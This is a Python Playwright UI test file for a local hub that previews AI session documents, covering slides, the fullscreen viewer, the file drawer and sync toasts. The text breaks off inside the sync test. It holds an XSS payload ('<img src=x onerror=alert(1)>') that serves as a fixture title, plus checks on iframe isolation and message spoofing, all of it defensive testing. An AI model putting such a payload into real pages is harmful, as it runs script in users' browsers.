"""Browser check of page.html against a real server on a fake home. Run: python3 -m tests.ui_check <screenshot dir>"""
import json, shutil, sys, tempfile, threading
from pathlib import Path

from playwright.sync_api import sync_playwright

import build, server, store
from tests.fake_home import make_home

CONTRAST = """() => {
  const lum = c => { const v = c.map(x => { x /= 255; return x <= .03928 ? x / 12.92 : Math.pow((x + .055) / 1.055, 2.4) });
    return .2126 * v[0] + .7152 * v[1] + .0722 * v[2] };
  const rgb = s => (s.match(/[\\d.]+/g) || []).map(Number);
  const bg = e => { for (; e; e = e.parentElement) { const c = rgb(getComputedStyle(e).backgroundColor);
    if (c.length === 3 || c[3] > .5) return c.slice(0, 3) } return [10, 10, 10] };
  const bad = [];
  for (const e of document.querySelectorAll('body *')) {
    if (!e.offsetParent || ![...e.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())) continue;
    const a = lum(rgb(getComputedStyle(e).color).slice(0, 3)), b = lum(bg(e));
    const r = (Math.max(a, b) + .05) / (Math.min(a, b) + .05);
    if (r < 4.5) bad.push(e.tagName + ' ' + e.textContent.trim().slice(0, 30) + ' ' + r.toFixed(1));
  }
  return [...new Set(bad)].slice(0, 8);
}"""
EVIL = "<img src=x onerror=alert(1)>"
FIXTURE = Path(__file__).parent / "fixtures/two_slides.pptx"
NOTE = "text=Đang xem bản dự phòng"


def list_files(home, paths) -> None:
    """Make the fake session mention these files so the hub is allowed to show them."""
    with (home / ".claude/projects/p/aaa.jsonl").open("a", encoding="utf-8") as f:
        for i, path in enumerate(paths):
            f.write(json.dumps({"type": "assistant", "timestamp": "2026-12-11T04:02:00Z", "message": {"id": f"m{i}{path.name}", "content": [
                {"type": "tool_use", "name": "Write", "input": {"file_path": str(path)}}]}}) + "\n")


def fake_quicklook(src: str, outdir: str) -> None:
    if Path(src).name == "dead.pptx":
        return
    d = Path(outdir) / "x.qlpreview"
    d.mkdir(parents=True)
    (d / "Preview.html").write_text("<p>quick look version</p>", encoding="utf-8")


def check_slides(browser, url, decks, opened, out) -> None:
    page = browser.new_page(viewport={"width": 1440, "height": 1000})
    errors, alerts, external, views = [], [], [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("dialog", lambda d: (alerts.append(d.message), d.dismiss()))
    page.on("request", lambda r: views.append(r.url) if r.url.endswith("/api/view") else
            None if r.url.startswith((url, "blob:", "data:")) else external.append(r.url))
    page.clock.install()
    page.goto(url)
    page.wait_for_selector("nav button")
    page.click("nav button:has-text('C-CodeX')")
    page.wait_for_selector("tr.s")

    def open_doc(name):
        # the list shows five documents until it is expanded
        if not page.locator(f".doc-name:has-text('{name}')").count():
            if not page.locator(".doc-more").count():
                page.click("tr.s >> nth=0")
            if not page.locator(f".doc-name:has-text('{name}')").count():
                page.click(".doc-more >> nth=0")
        page.click(f".doc-name:has-text('{name}') >> nth=0")

    def close_viewer():
        page.locator("dialog.viewer button:has-text('Đóng')").click()
        page.wait_for_selector("dialog.viewer", state="detached", timeout=3000)

    frame = page.frame_locator("dialog.viewer iframe")

    open_doc("deck.pptx")
    frame.get_by_text("Slide một").first.wait_for(timeout=15000)
    inner = page.locator("dialog.viewer iframe").element_handle().content_frame()
    reach = inner.evaluate("() => { try { return String(parent.TOKEN) } catch (e) { return 'blocked' } }")
    assert reach == "blocked", f"slides can read the page: {reach}"
    page.evaluate("postMessage({pptx: 'failed'}, '*')")
    page.wait_for_timeout(500)
    assert not page.locator(NOTE).count(), "a message from another window triggered the fallback"
    page.screenshot(path=f"{out}/slides.png")
    page.locator("dialog.viewer button:has-text('Mở bằng app')").click()
    page.wait_for_selector("dialog.viewer", state="detached", timeout=3000)
    assert opened[-1] == str(decks["deck"]), opened

    open_doc("broken.pptx")
    page.wait_for_selector(NOTE, timeout=15000)
    frame.get_by_text("quick look version").wait_for()
    page.screenshot(path=f"{out}/slides_fallback.png")
    close_viewer()

    open_doc("dead.pptx")
    page.wait_for_selector("text=Không xem được", timeout=15000)
    page.locator("dialog.viewer button:has-text('Mở bằng app')").click()
    page.wait_for_selector("dialog.viewer", state="detached", timeout=3000)
    assert opened[-1] == str(decks["dead"]), opened

    # a deck that never finishes loading: the fallback comes after the timeout, and not after closing
    page.context.route("**/deck.pptx", lambda r: None)
    open_doc("deck.pptx")
    page.wait_for_selector("dialog.viewer iframe")
    page.clock.fast_forward(21000)
    page.wait_for_selector(NOTE, timeout=15000)
    close_viewer()
    open_doc("deck.pptx")
    page.wait_for_selector("dialog.viewer iframe")
    close_viewer()
    before = len(views)
    page.clock.fast_forward(21000)
    page.wait_for_timeout(500)
    assert len(views) == before, "closing the viewer left the timeout running"
    page.context.unroute("**/deck.pptx")
    assert not (errors or alerts or external), (errors, alerts, external)

    open_doc("gone.pptx")
    frame.get_by_text("Slide một").first.wait_for(timeout=15000)
    decks["gone"].unlink()
    page.locator("dialog.viewer button:has-text('Mở bằng app')").click()
    page.wait_for_timeout(800)
    assert not alerts and page.locator("dialog.viewer [role=alert]").count() == 1 and page.locator("dialog.viewer").count() == 1, "a failed open must keep the viewer and say why"
    assert not errors, errors
    page.close()
    print("slides ok")


def check_fullscreen(browser, url, home, out) -> None:
    page = browser.new_page(viewport={"width": 1280, "height": 800})
    errors = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.add_init_script("window.HUB_POLL_MS = 300")
    stamp = {"mtime_ns": 1, "size": 1}
    page.route("**/api/file-stamp?*", lambda r: r.fulfill(json=stamp))

    def open_doc(name):
        page.evaluate("""async name => {
            const all = await Promise.all(DATA.map(async s => (await getSessionFiles(s)).map(f => ({...f, session_id:s.id}))));
            const f = all.flat().find(f => f.path.endsWith('/' + name));
            if (!f) throw new Error('Missing listed document');
            openViewer(f);
        }""", name)
        page.wait_for_selector("dialog.viewer iframe")

    def enter():
        page.get_by_role("button", name="Toàn màn hình", exact=True).click()
        page.wait_for_selector("dialog.viewer.fs[open]")
        page.wait_for_function("""() => {
            const d = document.querySelector('dialog.viewer');
            const b = d.getBoundingClientRect();
            return b.x === 0 && b.y === 0 && b.width === innerWidth && b.height === innerHeight &&
                d.querySelector('.vbody').getBoundingClientRect().top === 0 &&
                d.querySelector('.vhead').getBoundingClientRect().bottom <= 0;
        }""")

    def left():
        page.wait_for_selector("dialog.viewer[open]:not(.fs)")
        page.wait_for_function("document.fullscreenElement === null")

    try:
        page.goto(url)
        page.wait_for_selector("nav button")
        open_doc("plan.md")
        page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
        enter()
        page.mouse.move(100, 5)
        page.wait_for_function("document.querySelector('.vhead').getBoundingClientRect().top === 0")
        assert page.get_by_role("button", name="Thoát toàn màn hình", exact=True).is_visible()
        page.screenshot(path=f"{out}/viewer_fullscreen.png")

        # Mouse actions must not pin the header
        page.mouse.move(640, 400)
        before_reload = page.locator("dialog.viewer iframe").get_attribute("src")
        stamp["mtime_ns"] += 1
        page.get_by_role("button", name="Tải lại", exact=True).click()
        page.mouse.move(640, 400)
        page.wait_for_function("src => document.querySelector('dialog.viewer iframe')?.getAttribute('src') !== src", arg=before_reload)
        page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
        page.wait_for_function("document.querySelector('.vhead').getBoundingClientRect().bottom <= 0")
        stamp["mtime_ns"] += 1
        page.get_by_role("button", name="Đóng thông báo", exact=True).click()
        page.mouse.move(640, 400)
        page.wait_for_function("document.querySelector('.vhead').getBoundingClientRect().bottom <= 0")

        # Keyboard focus still reveals the controls
        page.keyboard.press("Shift+Tab")
        page.wait_for_function("document.querySelector('.vhead').getBoundingClientRect().top === 0")
        page.keyboard.press("Escape")
        left()
        page.keyboard.press("Escape")
        page.wait_for_selector("dialog.viewer", state="detached")

        open_doc("plan.md")
        enter()
        page.mouse.move(100, 5)
        page.get_by_role("button", name="Thoát toàn màn hình", exact=True).click()
        left()
        enter()
        page.frame_locator("dialog.viewer iframe").locator("h1").click()
        page.keyboard.press("Escape")
        left()
        page.keyboard.press("Escape")
        page.wait_for_selector("dialog.viewer", state="detached")

        # Messages from other windows cannot control the viewer
        open_doc("deck.pptx")
        page.frame_locator("dialog.viewer iframe").get_by_text("Slide một").first.wait_for(timeout=15000)
        src = page.locator("dialog.viewer iframe").get_attribute("src")
        enter()
        page.evaluate("""() => new Promise(resolve => {
            function received(e) {
                if (e.source !== window || !e.data || e.data.hubKey !== 'Escape') return;
                removeEventListener('message', received);
                resolve();
            }
            addEventListener('message', received);
            postMessage({hubKey: 'Escape'}, '*');
        })""")
        assert page.locator("dialog.viewer.fs[open]").count() == 1
        page.mouse.move(100, 5)
        page.get_by_role("button", name="Thoát toàn màn hình", exact=True).click()
        left()
        assert page.locator("dialog.viewer iframe").get_attribute("src") == src
        page.get_by_role("button", name="Đóng", exact=True).click()
        page.wait_for_selector("dialog.viewer", state="detached")

        # The CSS path works without the browser API
        page.evaluate("Object.defineProperty(document, 'fullscreenEnabled', {value: false, configurable: true})")
        open_doc("plan.md")
        enter()
        assert page.evaluate("document.fullscreenElement === null")
        page.keyboard.press("Escape")
        left()
        page.keyboard.press("Escape")
        page.wait_for_selector("dialog.viewer", state="detached")

        # A browser fullscreen exit must preserve the cancel guard
        for late_keydown in (False, True):
            open_doc("plan.md")
            enter()
            assert page.evaluate("""lateKeydown => {
                const d = document.querySelector('dialog.viewer');
                document.dispatchEvent(new Event('fullscreenchange'));
                if (lateKeydown) d.dispatchEvent(new KeyboardEvent('keydown', {key: 'Escape', bubbles: true}));
                const cancel = new Event('cancel', {cancelable: true});
                d.dispatchEvent(cancel);
                return cancel.defaultPrevented && d.open && !d.classList.contains('fs');
            }""", late_keydown), "browser fullscreen exit did not prevent dialog cancellation"
            page.get_by_role("button", name="Đóng", exact=True).click()
            page.wait_for_selector("dialog.viewer", state="detached")

        # Touch controls reserve space above the document
        touch = browser.new_page(viewport={"width": 1280, "height": 800}, has_touch=True)
        try:
            touch.goto(url)
            touch.wait_for_selector("nav button")
            touch.evaluate("async () => openViewer((await Promise.all(DATA.map(getSessionFiles))).flat().find(f => f.path.endsWith('/plan.md')))")
            assert touch.locator(".vedge").evaluate("e => getComputedStyle(e).display") == "none"
            touch.get_by_role("button", name="Toàn màn hình", exact=True).click()
            touch.wait_for_function("""() => {
                const d = document.querySelector('dialog.viewer.fs');
                if (!d) return false;
                const h = d.querySelector('.vhead');
                return matchMedia('(hover:none)').matches && getComputedStyle(h).position === 'static' &&
                    getComputedStyle(d.querySelector('.vtop')).display === 'none' &&
                    getComputedStyle(d.querySelector('.vedge')).display === 'none' &&
                    d.querySelector('.vbody').getBoundingClientRect().top >= h.getBoundingClientRect().bottom;
            }""")
        finally:
            touch.close()
        assert not errors, errors
    finally:
        page.close()
    print("fullscreen ok")


def check_drawer(browser, url, home, out) -> None:
    page = browser.new_page(viewport={"width": 1280, "height": 800})
    errors = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.add_init_script("window.HUB_POLL_MS = 300")

    def open_doc(name, session="aaa"):
        page.evaluate("""async ([name, id]) => {
            const s = DATA.find(s => s.id === id);
            openViewer((await sessionDetail(s)).files.find(f => f.path.endsWith('/' + name)), id);
        }""", [name, session])
        page.wait_for_selector("dialog.viewer iframe")

    def toggle():
        page.get_by_role("button", name="Danh sách file", exact=True).click()
        page.wait_for_selector(".vdrawer:not([hidden])")

    def choose(name):
        page.locator(".vdrawer").get_by_role("button", name=name, exact=True).click()
        page.wait_for_selector(f".vhead h2:text-is('{name}')")

    def gone():
        page.wait_for_selector("dialog.viewer", state="detached")

    try:
        page.goto(url)
        page.wait_for_selector("nav button")
        page.wait_for_function("async () => { const s = DATA.find(s => s.id === 'bbb'); return s && (await getSessionFiles(s)).some(f => f.path.endsWith('/drawer.md')); }")
        page.evaluate("""() => {
            state.project = 'C-CodeX';
            window.drawerLoads = {};
            const original = getSessionFiles;
            getSessionFiles = s => {
                drawerLoads[s.id] = (drawerLoads[s.id] || 0) + 1;
                return original(s);
            };
        }""")
        open_doc("plan.md")
        page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
        box = page.locator("dialog.viewer").bounding_box()
        page.mouse.move(box["x"] + 4, box["y"] + box["height"] / 2)
        page.wait_for_selector(".vdrawer:not([hidden])")
        assert page.locator(".vdrawer details").count() == 2
        page.wait_for_selector(".vdrawer button[aria-current=true]:text-is('plan.md')")
        assert page.evaluate("drawerLoads.aaa === 1 && !drawerLoads.bbb")
        page.locator(".vdrawer details:not([open]) summary").click()
        page.wait_for_selector(".vdrawer button:text-is('drawer.md')")
        page.locator('.vdrawer details[data-session=bbb] summary').click()
        page.locator('.vdrawer details[data-session=bbb] summary').click()
        choose("drawer.md")
        assert page.evaluate("drawerLoads.bbb === 1")
        page.frame_locator("dialog.viewer iframe").locator("h1", has_text="Drawer").wait_for()
        assert page.locator("dialog.viewer[open]").count() == 1
        page.get_by_role("button", name="Mở bằng app", exact=True).click()
        gone()

        open_doc("broken.pptx")
        page.wait_for_selector(".vnote")
        toggle()
        choose("plan.md")
        page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
        assert not page.locator(".vnote").count()

        # Hold the first response while the last selection finishes
        held = []
        page.route("**/api/view", lambda r: held.append(r) if r.request.post_data_json["path"].endswith('/drawer.md') else r.continue_())
        page.locator(".vdrawer details:not([open]) summary").click()
        with page.expect_request(lambda r: r.url.endswith('/api/view') and r.post_data_json['path'].endswith('/drawer.md')):
            choose("drawer.md")
        with page.expect_request(lambda r: r.url.endswith('/api/view') and r.post_data_json['path'].endswith('/plan.md')):
            choose("plan.md")
        page.frame_locator("dialog.viewer iframe").locator("h1", has_text="Plan").wait_for()
        assert len(held) == 1
        with page.expect_response(lambda r: r.url.endswith('/api/view') and r.request.post_data_json['path'].endswith('/drawer.md')) as obsolete:
            held[0].fulfill(json={"kind": "html", "url": "/obsolete-drawer-response"})
        obsolete.value.finished()
        page.frame_locator("dialog.viewer iframe").locator("h1", has_text="Plan").wait_for()
        assert page.locator("dialog.viewer iframe").get_attribute("src") != "/obsolete-drawer-response"
        page.unroute("**/api/view")
        assert page.locator(".vdrawer button[aria-current=true]").inner_text() == "plan.md"
        # Run the leave callback while keyboard focus is still inside
        assert page.evaluate("""() => {
            const drawer = document.querySelector('.vdrawer'), active = document.activeElement;
            const timer = window.setTimeout;
            try {
                window.setTimeout = fn => fn();
                drawer.dispatchEvent(new MouseEvent('mouseleave'));
                return !drawer.hidden && drawer.contains(active) && document.activeElement === active;
            } finally { window.setTimeout = timer; }
        }""")
        page.get_by_role("button", name="Danh sách file", exact=True).focus()
        page.mouse.move(1100, 700)
        page.wait_for_selector(".vdrawer[hidden]", state="attached")
        toggle()
        assert page.locator(".vdrawer button[aria-current=true]").evaluate("e => e === document.activeElement")
        assert not page.evaluate(CONTRAST)
        page.screenshot(path=f"{out}/viewer_drawer.png")
        page.keyboard.press("Escape")
        page.wait_for_selector(".vdrawer[hidden]", state="attached")
        assert page.get_by_role("button", name="Danh sách file").evaluate("e => e === document.activeElement")
        assert page.locator("dialog.viewer[open]").count() == 1

        page.get_by_role("button", name="Toàn màn hình", exact=True).click()
        page.wait_for_selector("dialog.viewer.fs")
        page.mouse.move(500, 5)
        toggle()
        page.keyboard.press("Escape")
        page.wait_for_selector(".vdrawer[hidden]", state="attached")
        assert page.locator("dialog.viewer.fs[open]").count() == 1
        page.keyboard.press("Escape")
        page.wait_for_selector("dialog.viewer[open]:not(.fs)")
        page.keyboard.press("Escape")
        gone()

        # An owning session hidden by filters still appears
        page.evaluate("state.tool = 'Codex'; state.from = '2099-01-01'")
        open_doc("plan.md")
        toggle()
        assert page.locator(".vdrawer details").count() == 2
        page.keyboard.press("Escape")
        page.keyboard.press("Escape")
        gone()
        page.evaluate("state.tool = ''; state.from = ''")
        page.set_viewport_size({"width": 390, "height": 844})
        open_doc("plan.md")
        toggle()
        page.wait_for_selector(".vdrawer button[aria-current=true]")
        bounds = page.locator(".vdrawer").bounding_box()
        assert bounds["x"] >= 0 and bounds["x"] + bounds["width"] <= 390
        assert page.locator("dialog.viewer").bounding_box()["width"] == 390
        page.screenshot(path=f"{out}/viewer_drawer_mobile.png")
        page.keyboard.press("Escape")
        page.keyboard.press("Escape")
        gone()
        assert not errors, errors
    finally:
        page.close()
    print("drawer ok")


def check_viewer_stale(browser, url, home, srv, out) -> None:
    page = browser.new_page(viewport={"width": 1280, "height": 800})
    errors, stamps = [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("request", lambda r: stamps.append(r.url) if "/api/file-stamp?" in r.url else None)
    page.add_init_script("window.HUB_POLL_MS = 300")
    plan = home / "Work/CCodex/plan.md"
    original = plan.read_bytes()
    original_renames = store.load(home)["renames"].copy()
    broken = home / "Work/CCodex/broken.pptx"
    original_deck = broken.read_bytes()

    def tick():
        for _ in range(2):
            with page.expect_response(lambda r: r.url.endswith("/api/version"), timeout=5000):
                pass

    def open_doc(name):
        page.evaluate("""async name => {
            const all = await Promise.all(DATA.map(async s => (await getSessionFiles(s)).map(f => ({...f, session_id:s.id}))));
            const f = all.flat().find(f => f.path.endsWith('/' + name));
            if (!f) throw new Error('Missing listed document');
            openViewer(f);
        }""", name)
        page.wait_for_selector("dialog.viewer[open]")

    try:
        page.goto(url)
        page.wait_for_selector("nav button")
        open_doc("plan.md")
        frame = page.frame_locator("dialog.viewer iframe")
        frame.locator("h1").wait_for()
        src = page.locator("dialog.viewer iframe").get_attribute("src")
        plan.write_text("# Nội dung mới\n", encoding="utf-8")
        store.update(home, lambda x: x["renames"].__setitem__("bbb", "Stale viewer sync"))
        srv.sync.invalidate()
        tick()
        page.wait_for_selector("dialog.viewer #toast:has-text('Tài liệu đã đổi')")
        page.wait_for_function("pendingData && pendingData.sessions.some(s => s.title === 'Stale viewer sync')")
        assert page.locator("dialog.viewer #toast:has-text('Tài liệu đã đổi')").count() == 1
        assert page.locator("dialog.viewer iframe").get_attribute("src") == src, "viewer reloaded automatically"
        assert frame.locator("h1").inner_text() == "Plan"
        assert not page.evaluate(CONTRAST), "low contrast in document toast"
        page.screenshot(path=f"{out}/viewer_stale.png")
        page.locator("#toast button[aria-label='Đóng thông báo']").click()
        assert page.get_by_role("button", name="Đóng", exact=True).evaluate("e => e === document.activeElement")
        tick()
        assert page.locator("#toast:has-text('Tài liệu đã đổi')").count() == 0, "dismissed stamp repeated"
        plan.write_text("# Bản mới tiếp theo\n", encoding="utf-8")
        tick()
        page.wait_for_selector("#toast:has-text('Tài liệu đã đổi')")
        page.locator("#toast button:has-text('Tải lại')").click()
        frame.locator("h1", has_text="Bản mới tiếp theo").wait_for()
        assert page.get_by_role("button", name="Đóng", exact=True).evaluate("e => e === document.activeElement")
        assert page.locator("dialog.viewer iframe").get_attribute("src") != src

        # Failed stamp requests stay silent
        page.route("**/api/file-stamp?*", lambda r: r.fulfill(status=500, json={"error": "test"}))
        plan.write_text("# Thay đổi khi lỗi dấu thời gian\n", encoding="utf-8")
        tick()
        assert page.locator("#toast:has-text('Tài liệu đã đổi')").count() == 0
        assert not errors, errors
        page.unroute("**/api/file-stamp?*")

        # An older preview reply cannot replace a newer reload
        plan.write_text("# Kiểm tra thứ tự tải\n", encoding="utf-8")
        tick()
        page.wait_for_selector("#toast:has-text('Tài liệu đã đổi')")
        page.evaluate("""() => {
            window.__reloadDoc = document.querySelector('#toast button.primary').onclick;
            const orig = window.fetch;
            let hold = true;
            window.fetch = async (u, opts) => {
                const r = await orig(u, opts);
                if (hold && String(u) === '/api/view') {
                    hold = false;
                    return new Promise(resolve => { window.__releaseView = () => resolve(r); });
                }
                return r;
            };
            window.__reloadDoc();
        }""")
        page.wait_for_function("typeof window.__releaseView === 'function'")
        page.evaluate("window.__reloadDoc()")
        frame.locator("h1", has_text="Kiểm tra thứ tự tải").wait_for()
        newest = page.locator("dialog.viewer iframe").get_attribute("src")
        page.evaluate("window.__releaseView()")
        tick()
        assert page.locator("dialog.viewer iframe").get_attribute("src") == newest, "older preview replaced newer reply"
        page.locator("dialog.viewer button:has-text('Đóng')").click()
        page.wait_for_selector("dialog.viewer", state="detached")
        before = len(stamps)
        tick()
        tick()
        assert len(stamps) == before, "stamp polling continued after close"

        open_doc("broken.pptx")
        page.wait_for_selector("dialog.viewer .vnote", timeout=15000)
        page.frame_locator("dialog.viewer iframe").get_by_text("quick look version").wait_for()
        shutil.copyfile(FIXTURE, broken)
        tick()
        page.wait_for_selector("#toast:has-text('Tài liệu đã đổi')")
        page.locator("#toast button:has-text('Tải lại')").click()
        page.wait_for_selector("dialog.viewer .vnote", state="detached")
        page.frame_locator("dialog.viewer iframe").get_by_text("Slide một").first.wait_for(timeout=15000)
        page.locator("dialog.viewer button:has-text('Đóng')").click()
        page.wait_for_selector("dialog.viewer", state="detached")
        before = len(stamps)
        tick()
        assert len(stamps) == before, "deck stamp polling continued after close"
        assert not errors, errors
    finally:
        page.close()
        plan.write_bytes(original)
        broken.write_bytes(original_deck)
        def restore_title(st):
            if "bbb" in original_renames:
                st["renames"]["bbb"] = original_renames["bbb"]
            else:
                st["renames"].pop("bbb", None)
        store.update(home, restore_title)
        srv.sync.invalidate()
    print("viewer stale ok")


def check_sync(browser, url, home, srv, out) -> None:
    page = browser.new_page(viewport={"width": 1280, "height": 500})
    errors, alerts, external, loads = [], [], [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("dialog", lambda d: (alerts.append(d.message), d.dismiss()))
    page.on("request", lambda r: None if r.url.startswith((url, "blob:", "data:")) else external.append(r.url))
    page.on("load", lambda: loads.append(1))
    page.add_init_script("window.HUB_POLL_MS = 300")
    page.goto(url)
    page.wait_for_selector("nav button")
    page.click("nav button:has-text('C-CodeX')")
    page.wait_for_selector("tr.s")
    page.mouse.move(5, 5)
    page.evaluate("document.activeElement && document.activeElement.blur()")

    def rename(sid, title):
        store.update(home, lambda x: x["renames"].__setitem__(sid, title))
        srv.sync.invalidate()

    def wait_polls(n=2):
        for _ in range(n):
            with page.expect_response(lambda r: r.url.endswith("/api/version"), timeout=5000):
                pass

    # (0) render/collect helpers are synchronous, only expanded row uses getSessionFiles promise
    sync_api = page.evaluate("""() => {
        const pf = projectFiles(true);
        const pl = projectLinks();
        const col = collect(DATA, 'files', 'path', state.project);
        let pcEl = false;
        try { pcEl = pinnedCard() instanceof HTMLElement; } catch (e) {}
        const r = render();
        return {
            pfArr: Array.isArray(pf),
            plArr: Array.isArray(pl),
            colArr: Array.isArray(col),
            pcEl: pcEl,
            renderUndef: r === undefined,
            noRenderSeq: typeof renderSeq === 'undefined',
            gsfPromise: typeof getSessionFiles(DATA[0]).then === 'function',
            gsuPromise: typeof getSessionUrls(DATA[0]).then === 'function',
        };
    }""")
    assert all(sync_api.values()), f"sync API contract failed: {sync_api}"
    delayed_ok = page.evaluate("""() => new Promise(resolve => {
        const orig = window.getSessionFiles;
        let done;
        window.getSessionFiles = s => new Promise(r => { done = () => orig(s).then(r); });
        sessionCache.clear(); previousSessions.clear();
        state.open = 'aaa';
        render();
        const tbl = document.querySelector('main table');
        const hadDetail = document.querySelectorAll('tr.d').length === 1;
        const hadDocsBefore = document.querySelectorAll('tr.d .doc').length;
        if (done) done();
        setTimeout(() => {
            const sameTbl = document.querySelector('main table') === tbl;
            const docsAfter = document.querySelectorAll('tr.d .doc').length;
            window.getSessionFiles = orig;
            state.open = null;
            render();
            resolve({hadDetail, hadDocsBefore, sameTbl, docsAfter});
        }, 30);
    })""")
    assert delayed_ok["hadDetail"] and delayed_ok["hadDocsBefore"] == 0 and delayed_ok["sameTbl"] and delayed_ok["docsAfter"] > 0, delayed_ok
    page.mouse.move(5, 5)
    page.evaluate("document.activeElement && document.activeElement.blur()")

    # (a) idle update appears without reload or toast
    loads_before = len(loads)
    rename("bbb", "Sync idle title")
    page.wait_for_selector("text=Sync idle title", timeout=5000)
    assert len(loads) == loads_before, "idle sync reloaded the page"
    assert page.locator("#toast").count() == 0, "idle sync showed a toast"

    # (b) expanded session delays apply and keeps scroll, search, and same expanded row
    page.fill("input[type=search]", "Cập nhật")
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.click("tr.s >> nth=0")
    page.wait_for_selector("tr.d")
    page.mouse.move(5, 5)
    page.evaluate("window.scrollTo(0, 120)")
    sy = page.evaluate("window.scrollY")
    assert sy > 0, f"page did not scroll: {sy}"
    assert EVIL in page.locator("tr.s[aria-expanded=true]").inner_text(), "unexpected expanded row"
    rename("aaa", "Sync expanded title")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    low = page.evaluate(CONTRAST)
    assert not low, f"low contrast with toast on page: {low}"
    # hub toast must not rebuild when another version arrives while reading
    page.locator("#toast button.primary").focus()
    page.evaluate("window.__toastBtn = document.querySelector('#toast button.primary')")
    rename("aaa", "Sync expanded v2")
    page.wait_for_function("pendingData && pendingData.sessions.some(s => s.title === 'Sync expanded v2')", timeout=5000)
    same_toast = page.evaluate("document.querySelector('#toast button.primary') === window.__toastBtn && document.activeElement === window.__toastBtn")
    assert same_toast, "hub toast rebuilt on new version while reading"
    assert page.locator("text=Sync expanded v2").count() == 0, "applied while session was expanded"
    assert page.locator("tr.d").count() == 1, "expanded row collapsed on sync"
    assert EVIL in page.locator("tr.s[aria-expanded=true]").inner_text(), "expanded row changed while reading"
    assert page.evaluate("window.scrollY") == sy, "scrollY changed while reading"
    assert page.locator("input[type=search]").input_value() == "Cập nhật", "search value changed"
    page.locator("#toast button:has-text('Cập nhật')").click()
    page.wait_for_selector("text=Sync expanded v2", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    assert page.locator("tr.d").count() == 1, "expanded row collapsed on apply"
    assert "Sync expanded v2" in page.locator("tr.s[aria-expanded=true]").inner_text(), "different row expanded after apply"
    assert page.evaluate("window.scrollY") == sy, "scrollY changed on apply"
    assert page.locator("input[type=search]").input_value() == "Cập nhật", "search value changed on apply"
    wait_polls(2)
    assert page.locator("#toast").count() == 0, "view replies re-showed hub toast after apply"
    # A user-requested view renders while the session remains expanded in state.
    page.fill("input[type=search]", "")
    with page.expect_response(lambda r: "/api/docs?" in r.url and "limit=50" in r.url):
        page.click(".tabs button[data-tab=docs]")
    page.wait_for_selector("#results .doc-name", timeout=5000)
    assert page.evaluate("state.open") == "aaa", "tab switch forgot expanded session"
    wait_polls(2)
    assert page.locator("#toast").count() == 0, "tab reply showed a hub toast"
    page.click(".tabs button[data-tab=over]")
    page.wait_for_selector("tr.d")
    page.fill("input[type=search]", "Cập nhật")
    page.evaluate("document.activeElement && document.activeElement.blur()")
    # close button hides toast and it stays hidden on subsequent ticks
    rename("aaa", "Sync closed toast")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    page.locator("#toast button[aria-label='Đóng thông báo']").click()
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    wait_polls(2)
    assert page.locator("#toast").count() == 0, "closed hub toast re-showed on tick"
    page.mouse.move(5, 5)
    page.locator("tr.s >> nth=0").dispatch_event("click")
    page.wait_for_selector("tr.d", state="detached", timeout=5000)
    page.wait_for_selector("text=Sync closed toast", timeout=5000)
    page.fill("input[type=search]", "")
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.mouse.move(5, 5)
    page.evaluate("window.scrollTo(0, 0)")

    # (1) not stuck in reading when expanded row is hidden by search, moved, or removed by sync
    page.click("tr.s >> nth=0")
    page.wait_for_selector("tr.d")
    page.fill("input[type=search]", "Phiên bbb")
    page.wait_for_selector("tr.d", state="detached", timeout=5000)
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.mouse.move(5, 5)
    rename("bbb", "Sync unblocked search")
    page.wait_for_selector("text=Sync unblocked search", timeout=5000)
    page.fill("input[type=search]", "")
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.mouse.move(5, 5)
    page.click("tr.s:has-text('Sync unblocked search')")
    page.wait_for_selector("tr.d")
    page.locator("tr.d select[aria-label='Chuyển sang nhóm']").select_option("Chưa phân loại")
    page.wait_for_selector("tr.d", state="detached", timeout=5000)
    assert page.evaluate("state.open") is None, "state.open was not cleared after moving session"
    # the pointer is still over the session table, which counts as reading
    page.mouse.move(5, 5)
    store.update(home, lambda x: (x["choices"].__setitem__("bbb", "C-CodeX"), x["moves"].pop("bbb", None)))
    srv.sync.invalidate()
    page.wait_for_selector("text=Sync unblocked search", timeout=5000)
    page.click("tr.s:has-text('Sync unblocked search')")
    page.wait_for_selector("tr.d")
    page.mouse.move(5, 5)
    store.update(home, lambda x: x["choices"].__setitem__("bbb", "Chưa phân loại"))
    srv.sync.invalidate()
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    page.locator("#toast button:has-text('Cập nhật')").click()
    page.wait_for_selector("tr.d", state="detached", timeout=5000)
    assert page.evaluate("state.open") is None, "state.open was not cleared when session removed by sync"
    store.update(home, lambda x: x["choices"].__setitem__("bbb", "C-CodeX"))
    srv.sync.invalidate()
    page.wait_for_selector("text=Sync unblocked search", timeout=5000)

    # (2) keyboard focus-visible in nav or main counts as reading, and keyboard apply restores focus or falls back to main
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.mouse.move(5, 5)
    page.keyboard.press("Tab")
    nav_focus_ok = page.evaluate("document.querySelector('nav').contains(document.activeElement) && document.activeElement.matches(':focus-visible')")
    assert nav_focus_ok, "Tab did not focus-visible a nav item"
    nav_proj_text = page.evaluate("window.__navFocus = document.activeElement.outerHTML; document.activeElement.textContent")
    rename("bbb", "Sync nav kbd")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync nav kbd").count() == 0, "applied while nav had keyboard focus"
    assert page.evaluate("document.activeElement.outerHTML === window.__navFocus"), "nav keyboard focus dropped"
    page.locator("#toast button.primary").focus()
    page.keyboard.press("Enter")
